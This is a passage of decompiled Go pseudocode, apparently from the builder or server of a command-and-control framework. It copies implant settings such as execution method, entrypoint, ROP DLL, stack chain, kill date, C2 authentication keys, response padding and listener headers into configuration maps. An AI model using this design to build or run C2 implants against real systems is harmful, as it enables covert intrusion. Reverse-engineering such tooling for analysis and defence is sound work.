    if ( dword_B89DB0 != 0 )
    {
      v157 = runtime.gcWriteBarrier2();
      v156 = v420;
      *v157 = (void *)v420;
      v157[1] = (void *)v155[1];
    }
    else
    {
      v156 = v420;
    }
    v155[1] = v156;
    v420 = runtime.convTstring(*v385, v385[1]);
    v158 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "exec_method", 11);
    *v158 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v160 = runtime.gcWriteBarrier2();
      v159 = v420;
      *v160 = (void *)v420;
      v160[1] = (void *)v158[1];
    }
    else
    {
      v159 = v420;
    }
    v158[1] = v159;
  }
  v442 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "entrypoint", 10);
  if ( v442._1 != 0 )
  {
    if ( *(RTYPE **)v442._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v442._0, &RTYPE_string, &`RTYPE_interface {}`);
    v387 = *(_QWORD **)(v442._0 + 8LL);
    v420 = runtime.convTstring(*v387, v387[1]);
    v161 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "entrypoint", 10);
    *v161 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v163 = runtime.gcWriteBarrier2();
      v162 = v420;
      *v163 = (void *)v420;
      v163[1] = (void *)v161[1];
    }
    else
    {
      v162 = v420;
    }
    v161[1] = v162;
    v420 = runtime.convTstring(*v387, v387[1]);
    v164 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "entrypoint", 10);
    *v164 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v166 = runtime.gcWriteBarrier2();
      v165 = v420;
      *v166 = (void *)v420;
      v166[1] = (void *)v164[1];
    }
    else
    {
      v165 = v420;
    }
    v164[1] = v165;
  }
  v443 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "entrypoint_offset", 17);
  if ( v443._1 != 0 )
  {
    if ( *(RTYPE **)v443._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v443._0, &RTYPE_string, &`RTYPE_interface {}`);
    v386 = *(_QWORD **)(v443._0 + 8LL);
    v420 = runtime.convTstring(*v386, v386[1]);
    v167 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "entrypoint_offset", 17);
    *v167 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v169 = runtime.gcWriteBarrier2();
      v168 = v420;
      *v169 = (void *)v420;
      v169[1] = (void *)v167[1];
    }
    else
    {
      v168 = v420;
    }
    v167[1] = v168;
    v420 = runtime.convTstring(*v386, v386[1]);
    v170 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "entrypoint_offset", 17);
    *v170 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v172 = runtime.gcWriteBarrier2();
      v171 = v420;
      *v172 = (void *)v420;
      v172[1] = (void *)v170[1];
    }
    else
    {
      v171 = v420;
    }
    v170[1] = v171;
  }
  v444 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "rop_dll", 7);
  if ( v444._1 != 0 )
  {
    if ( *(RTYPE **)v444._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v444._0, &RTYPE_string, &`RTYPE_interface {}`);
    v397 = *(_QWORD **)(v444._0 + 8LL);
    v420 = runtime.convTstring(*v397, v397[1]);
    v173 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "rop_dll", 7);
    *v173 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v175 = runtime.gcWriteBarrier2();
      v174 = v420;
      *v175 = (void *)v420;
      v175[1] = (void *)v173[1];
    }
    else
    {
      v174 = v420;
    }
    v173[1] = v174;
    v420 = runtime.convTstring(*v397, v397[1]);
    v176 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "rop_dll", 7);
    *v176 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v178 = runtime.gcWriteBarrier2();
      v177 = v420;
      *v178 = (void *)v420;
      v178[1] = (void *)v176[1];
    }
    else
    {
      v177 = v420;
    }
    v176[1] = v177;
  }
  v445 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "stack_chain", 11);
  if ( v445._1 != 0 )
  {
    if ( *(RTYPE **)v445._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v445._0, &RTYPE_string, &`RTYPE_interface {}`);
    v395 = *(_QWORD **)(v445._0 + 8LL);
    v420 = runtime.convTstring(*v395, v395[1]);
    v179 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "stack_chain", 11);
    *v179 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v181 = runtime.gcWriteBarrier2();
      v180 = v420;
      *v181 = (void *)v420;
      v181[1] = (void *)v179[1];
    }
    else
    {
      v180 = v420;
    }
    v179[1] = v180;
    v420 = runtime.convTstring(*v395, v395[1]);
    v182 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "stack_chain", 11);
    *v182 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v184 = runtime.gcWriteBarrier2();
      v183 = v420;
      *v184 = (void *)v420;
      v184[1] = (void *)v182[1];
    }
    else
    {
      v183 = v420;
    }
    v182[1] = v183;
  }
  v446 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "fallback", 8);
  if ( v446._1 != 0 )
  {
    if ( *(RTYPE **)v446._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v446._0, &RTYPE_string, &`RTYPE_interface {}`);
    v409 = *(_QWORD **)(v446._0 + 8LL);
    v420 = runtime.convTstring(*v409, v409[1]);
    v185 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "fallback", 8);
    *v185 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v187 = runtime.gcWriteBarrier2();
      v186 = v420;
      *v187 = (void *)v420;
      v187[1] = (void *)v185[1];
    }
    else
    {
      v186 = v420;
    }
    v185[1] = v186;
    v420 = runtime.convTstring(*v409, v409[1]);
    v188 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "fallback", 8);
    *v188 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v190 = runtime.gcWriteBarrier2();
      v189 = v420;
      *v190 = (void *)v420;
      v190[1] = (void *)v188[1];
    }
    else
    {
      v189 = v420;
    }
    v188[1] = v189;
  }
  v191 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "fallback_counter", 16);
  if ( *(RTYPE **)v191 == &RTYPE_float64 )
  {
    v382 = (__int64)**(double **)(v191 + 8);
    v420 = runtime.convT64(v382);
    v192 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "fallback_counter", 16);
    *v192 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v194 = runtime.gcWriteBarrier2();
      v193 = v420;
      *v194 = (void *)v420;
      v194[1] = (void *)v192[1];
    }
    else
    {
      v193 = v420;
    }
    v192[1] = v193;
    v420 = runtime.convT64(v382);
    v195 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "fallback_counter", 16);
    *v195 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v197 = runtime.gcWriteBarrier2();
      v196 = v420;
      *v197 = (void *)v420;
      v197[1] = (void *)v195[1];
    }
    else
    {
      v196 = v420;
    }
    v195[1] = v196;
  }
  v447 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "killdate", 8);
  if ( v447._1 != 0 )
  {
    if ( *(RTYPE **)v447._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v447._0, &RTYPE_string, &`RTYPE_interface {}`);
    v404 = *(_QWORD **)(v447._0 + 8LL);
    v420 = runtime.convTstring(*v404, v404[1]);
    v198 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "killdate", 8);
    *v198 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v200 = runtime.gcWriteBarrier2();
      v199 = v420;
      *v200 = (void *)v420;
      v200[1] = (void *)v198[1];
    }
    else
    {
      v199 = v420;
    }
    v198[1] = v199;
    v420 = runtime.convTstring(*v404, v404[1]);
    v201 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "killdate", 8);
    *v201 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v203 = runtime.gcWriteBarrier2();
      v202 = v420;
      *v203 = (void *)v420;
      v203[1] = (void *)v201[1];
    }
    else
    {
      v202 = v420;
    }
    v201[1] = v202;
  }
  v448 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "key_strategy_type", 17);
  if ( v448._1 != 0 )
  {
    if ( *(RTYPE **)v448._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v448._0, &RTYPE_string, &`RTYPE_interface {}`);
    v393 = *(_QWORD **)(v448._0 + 8LL);
    v420 = runtime.convTstring(*v393, v393[1]);
    v204 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "key_strategy_type", 17);
    *v204 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v206 = runtime.gcWriteBarrier2();
      v205 = v420;
      *v206 = (void *)v420;
      v206[1] = (void *)v204[1];
    }
    else
    {
      v205 = v420;
    }
    v204[1] = v205;
    v420 = runtime.convTstring(*v393, v393[1]);
    v207 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "key_strategy_type", 17);
    *v207 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v209 = runtime.gcWriteBarrier2();
      v208 = v420;
      *v209 = (void *)v420;
      v209[1] = (void *)v207[1];
    }
    else
    {
      v208 = v420;
    }
    v207[1] = v208;
  }
  v449 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "key_strategy_value", 18);
  if ( v449._1 != 0 )
  {
    if ( *(RTYPE **)v449._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v449._0, &RTYPE_string, &`RTYPE_interface {}`);
    v392 = *(_QWORD **)(v449._0 + 8LL);
    v420 = runtime.convTstring(*v392, v392[1]);
    v210 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "key_strategy_value", 18);
    *v210 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v212 = runtime.gcWriteBarrier2();
      v211 = v420;
      *v212 = (void *)v420;
      v212[1] = (void *)v210[1];
    }
    else
    {
      v211 = v420;
    }
    v210[1] = v211;
    v420 = runtime.convTstring(*v392, v392[1]);
    v213 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "key_strategy_value", 18);
    *v213 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v215 = runtime.gcWriteBarrier2();
      v214 = v420;
      *v215 = (void *)v420;
      v215[1] = (void *)v213[1];
    }
    else
    {
      v214 = v420;
    }
    v213[1] = v214;
  }
  v450 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "mutate_data_method", 18);
  v354 = (_QWORD *)v450._0;
  v216 = *(RTYPE **)v450._0;
  if ( v450._1 != 0 )
  {
    v390 = *(_QWORD **)(v450._0 + 8LL);
    v360 = v216;
    v451 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "mutate_data_file", 16);
    v354 = (_QWORD *)v451._0;
    if ( v451._1 != 0 )
    {
      if ( v360 != &RTYPE_string )
        runtime.panicdottypeE(v360, &RTYPE_string, &`RTYPE_interface {}`);
      v391 = *(_QWORD **)(v451._0 + 8LL);
      v361 = *(RTYPE **)v451._0;
      v420 = runtime.convTstring(*v390, v390[1]);
      v217 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "mutate_data_method", 18);
      *v217 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v219 = runtime.gcWriteBarrier2();
        v218 = v420;
        *v219 = (void *)v420;
        v219[1] = (void *)v217[1];
      }
      else
      {
        v218 = v420;
      }
      v217[1] = v218;
      if ( v361 != &RTYPE_string )
        runtime.panicdottypeE(v361, &RTYPE_string, &`RTYPE_interface {}`);
      v420 = runtime.convTstring(*v391, v391[1]);
      v220 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "mutate_data_file", 16);
      *v220 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v222 = runtime.gcWriteBarrier2();
        v221 = v420;
        *v222 = (void *)v420;
        v222[1] = (void *)v220[1];
      }
      else
      {
        v221 = v420;
      }
      v220[1] = v221;
      v420 = runtime.convTstring(*v390, v390[1]);
      v223 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "mutate_data_method", 18);
      *v223 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v225 = runtime.gcWriteBarrier2();
        v224 = v420;
        *v225 = (void *)v420;
        v225[1] = (void *)v223[1];
      }
      else
      {
        v224 = v420;
      }
      v223[1] = v224;
      v420 = runtime.convTstring(*v391, v391[1]);
      v354 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "mutate_data_file", 16);
      *v354 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v227 = runtime.gcWriteBarrier2();
        v226 = v420;
        *v227 = (void *)v420;
        v227[1] = (void *)v354[1];
      }
      else
      {
        v226 = v420;
      }
      v354[1] = v226;
    }
  }
  if ( v355 != 0 )
  {
    if ( v356 != 0 )
    {
      v379 = (__int64)v380;
      v228 = runtime.makeslice(&RTYPE_string, (__int64)v380, (__int64)v380);
      v420 = v228;
      v229 = 0;
      while ( v229 < v379 )
      {
        v367 = v229;
        v342 = main.GenNonce(v228);
        if ( v343 < 0x10 )
          runtime.panicSliceAlen(v342, v343, 16);
        v344 = v367;
        v345 = 16 * v367;
        v346 = v420;
        *(_QWORD *)(v420 + 16 * v367 + 8) = 16;
        if ( dword_B89DB0 != 0 )
        {
          v347 = runtime.gcWriteBarrier2();
          *v347 = (void *)v342;
          v347[1] = *(void **)(v346 + v345);
        }
        *(_QWORD *)(v346 + v345) = v342;
        v229 = v344 + 1;
        v228 = v346;
      }
      v420 = runtime.convTslice(v228, v379, v379);
      v348 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
      *v348 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v350 = runtime.gcWriteBarrier2();
        v349 = v420;
        *v350 = (void *)v420;
        v350[1] = (void *)v348[1];
      }
      else
      {
        v349 = v420;
      }
      v348[1] = v349;
      v420 = runtime.convT64(v379);
      v351 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "auth_count", 10);
      *v351 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v353 = runtime.gcWriteBarrier2();
        v352 = v420;
        *v353 = (void *)v420;
        v353[1] = (void *)v351[1];
      }
      else
      {
        v352 = v420;
      }
      v351[1] = v352;
    }
    else
    {
      v230 = main.interface2slice(v378, v413);
      v374 = v231;
      v420 = runtime.convTslice(v230, v231, v232);
      v233 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
      *v233 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v235 = runtime.gcWriteBarrier2();
        v234 = v420;
        *v235 = (void *)v420;
        v235[1] = (void *)v233[1];
      }
      else
      {
        v234 = v420;
      }
      v233[1] = v234;
      v420 = runtime.convT64(v374);
      v236 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "auth_count", 10);
      *v236 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v238 = runtime.gcWriteBarrier2();
        v237 = v420;
        *v238 = (void *)v420;
        v238[1] = (void *)v236[1];
      }
      else
      {
        v237 = v420;
      }
      v236[1] = v237;
    }
  }
  else if ( v356 != 0 )
  {
    v239 = main.GenNonce((__int64)v354);
    if ( v240 < 0x10 )
      runtime.panicSliceAlen(v239, v240, 16);
    v418 = (uint8 *)v239;
    `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
    (*`p_[1]string`)[0].len = 16;
    if ( dword_B89DB0 != 0 )
    {
      v242 = runtime.gcWriteBarrier1();
      v241 = v418;
      *v242 = v418;
    }
    else
    {
      v241 = v418;
    }
    (*`p_[1]string`)[0].str = v241;
    v420 = runtime.convTslice((string *)`p_[1]string`, 1, 1);
    v243 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
    *v243 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v245 = runtime.gcWriteBarrier2();
      v244 = v420;
      *v245 = (void *)v420;
      v245[1] = (void *)v243[1];
    }
    else
    {
      v244 = v420;
    }
    v243[1] = v244;
    v246 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "auth_count", 10);
    *v246 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v247 = (void *)v246[1];
      *runtime.gcWriteBarrier1() = v247;
    }
    v246[1] = &unk_90EFC0;
  }
  else
  {
    v248 = (void **)main.interface2slice(v378, v413);
    v373 = v249;
    v411 = v248;
    v434 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
    if ( v373 == 0 )
      runtime.panicIndex(0, (string *)v250, 0);
    v251 = *v411;
    (*v434)[0].len = (__int64)v411[1];
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v251;
    (*v434)[0].str = (uint8 *)v251;
    v420 = runtime.convTslice((string *)v434, 1, 1);
    v252 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
    *v252 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v254 = runtime.gcWriteBarrier2();
      v253 = v420;
      *v254 = (void *)v420;
      v254[1] = (void *)v252[1];
    }
    else
    {
      v253 = v420;
    }
    v252[1] = v253;
    v255 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "auth_count", 10);
    *v255 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v256 = (void *)v255[1];
      *runtime.gcWriteBarrier1() = v256;
    }
    v255[1] = &unk_90EFC0;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend", 7)._1 != 0 )
  {
    v258 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend", 7);
    if ( *(RTYPE **)v258 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v258, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v258 + 8), *(_QWORD *)(*(_QWORD *)(v258 + 8) + 8LL));
    v259 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "prepend", 7);
    *v259 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v261 = runtime.gcWriteBarrier2();
      v260 = v420;
      *v261 = (void *)v420;
      v261[1] = (void *)v259[1];
    }
    else
    {
      v260 = v420;
    }
    v259[1] = v260;
    v262 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend", 7);
    if ( *(RTYPE **)v262 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v262, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v262 + 8), *(_QWORD *)(*(_QWORD *)(v262 + 8) + 8LL));
    v263 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "prepend", 7);
    *v263 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v265 = runtime.gcWriteBarrier2();
      v264 = v420;
      *v265 = (void *)v420;
      v265[1] = (void *)v263[1];
    }
    else
    {
      v264 = v420;
    }
    v263[1] = v264;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "append", 6)._1 != 0 )
  {
    v266 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "append", 6);
    if ( *(RTYPE **)v266 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v266, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v266 + 8), *(_QWORD *)(*(_QWORD *)(v266 + 8) + 8LL));
    v267 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "append", 6);
    *v267 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v269 = runtime.gcWriteBarrier2();
      v268 = v420;
      *v269 = (void *)v420;
      v269[1] = (void *)v267[1];
    }
    else
    {
      v268 = v420;
    }
    v267[1] = v268;
    v270 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "append", 6);
    if ( *(RTYPE **)v270 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v270, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v270 + 8), *(_QWORD *)(*(_QWORD *)(v270 + 8) + 8LL));
    v271 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "append", 6);
    *v271 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v273 = runtime.gcWriteBarrier2();
      v272 = v420;
      *v273 = (void *)v420;
      v273[1] = (void *)v271[1];
    }
    else
    {
      v272 = v420;
    }
    v271[1] = v272;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend_response", 16)._1 != 0 )
  {
    v274 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend_response", 16);
    if ( *(RTYPE **)v274 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v274, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v274 + 8), *(_QWORD *)(*(_QWORD *)(v274 + 8) + 8LL));
    v275 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "prepend_response", 16);
    *v275 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v277 = runtime.gcWriteBarrier2();
      v276 = v420;
      *v277 = (void *)v420;
      v277[1] = (void *)v275[1];
    }
    else
    {
      v276 = v420;
    }
    v275[1] = v276;
    v278 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "prepend_response", 16);
    if ( *(RTYPE **)v278 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v278, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v278 + 8), *(_QWORD *)(*(_QWORD *)(v278 + 8) + 8LL));
    v279 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "prepend_response", 16);
    *v279 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v281 = runtime.gcWriteBarrier2();
      v280 = v420;
      *v281 = (void *)v420;
      v281[1] = (void *)v279[1];
    }
    else
    {
      v280 = v420;
    }
    v279[1] = v280;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "append_response", 15)._1 != 0 )
  {
    v282 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "append_response", 15);
    if ( *(RTYPE **)v282 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v282, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v282 + 8), *(_QWORD *)(*(_QWORD *)(v282 + 8) + 8LL));
    v283 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "append_response", 15);
    *v283 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v285 = runtime.gcWriteBarrier2();
      v284 = v420;
      *v285 = (void *)v420;
      v285[1] = (void *)v283[1];
    }
    else
    {
      v284 = v420;
    }
    v283[1] = v284;
    v286 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "append_response", 15);
    if ( *(RTYPE **)v286 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v286, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v286 + 8), *(_QWORD *)(*(_QWORD *)(v286 + 8) + 8LL));
    v287 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "append_response", 15);
    *v287 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v289 = runtime.gcWriteBarrier2();
      v288 = v420;
      *v289 = (void *)v420;
      v289[1] = (void *)v287[1];
    }
    else
    {
      v288 = v420;
    }
    v287[1] = v288;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v419, "empty_response", 14)._1 != 0 )
  {
    v290 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "empty_response", 14);
    if ( *(RTYPE **)v290 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v290, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v290 + 8), *(_QWORD *)(*(_QWORD *)(v290 + 8) + 8LL));
    v291 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v403, "empty_response", 14);
    *v291 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v293 = runtime.gcWriteBarrier2();
      v292 = v420;
      *v293 = (void *)v420;
      v293[1] = (void *)v291[1];
    }
    else
    {
      v292 = v420;
    }
    v291[1] = v292;
    v294 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v419, "empty_response", 14);
    if ( *(RTYPE **)v294 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v294, &RTYPE_string, &`RTYPE_interface {}`);
    v420 = runtime.convTstring(**(_QWORD **)(v294 + 8), *(_QWORD *)(*(_QWORD *)(v294 + 8) + 8LL));
    v295 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "empty_response", 14);
    *v295 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v297 = runtime.gcWriteBarrier2();
      v296 = v420;
      *v297 = (void *)v420;
      v297[1] = (void *)v295[1];
    }
    else
    {
      v296 = v420;
    }
    v295[1] = v296;
  }
  if ( v362 != 0 )
  {
    v420 = runtime.convTstring(v396, v362);
    v298 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "host", 4);
    *v298 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v300 = runtime.gcWriteBarrier2();
      v299 = v420;
      *v300 = (void *)v420;
      v300[1] = (void *)v298[1];
    }
    else
    {
      v299 = v420;
    }
    v298[1] = v299;
  }
  else
  {
    v420 = runtime.convTstring(v408, v368);
    v301 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "host", 4);
    *v301 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v303 = runtime.gcWriteBarrier2();
      v302 = v420;
      *v303 = (void *)v420;
      v303[1] = (void *)v301[1];
    }
    else
    {
      v302 = v420;
    }
    v301[1] = v302;
  }
  v304 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
  if ( (RTYPE *)*v304 != &`RTYPE_[]string` )
    runtime.panicdottypeE(*v304, &`RTYPE_[]string`, &`RTYPE_interface {}`);
  if ( *(_QWORD *)(v304[1] + 8LL) != 0 )
  {
    v305 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v403, "c2_authkeys", 11);
    if ( (RTYPE *)*v305 != &`RTYPE_[]string` )
      runtime.panicdottypeE(*v305, &`RTYPE_[]string`, &`RTYPE_interface {}`);
    v306 = v305[1];
    if ( *(_QWORD *)(v306 + 8) == 0 )
      runtime.panicIndex(0, &`RTYPE_[]string`, 0);
    v420 = runtime.convTstring(**(_QWORD **)v306, *(_QWORD *)(*(_QWORD *)v306 + 8LL));
    v307 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v401, "c2_auth", 7);
    *v307 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v309 = runtime.gcWriteBarrier2();
      v308 = v420;
      *v309 = (void *)v420;
      v309[1] = (void *)v307[1];
    }
    else
    {
      v308 = v420;
    }
    v307[1] = v308;
  }
  v310 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v421, "listener", 8);
  if ( (RTYPE *)*v310 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v310, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v452 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v310[1], "request_headers", 15);
  if ( v452._1 != 0 )
  {
    v311 = *(RTYPE **)v452._0;
    v359 = v311;
    v312 = *(RTYPE **)(v452._0 + 8LL);
    v389 = v312;
    if ( v311 != nullptr )
    {
      if ( v311 != &`RTYPE_map[string]interface {}` )
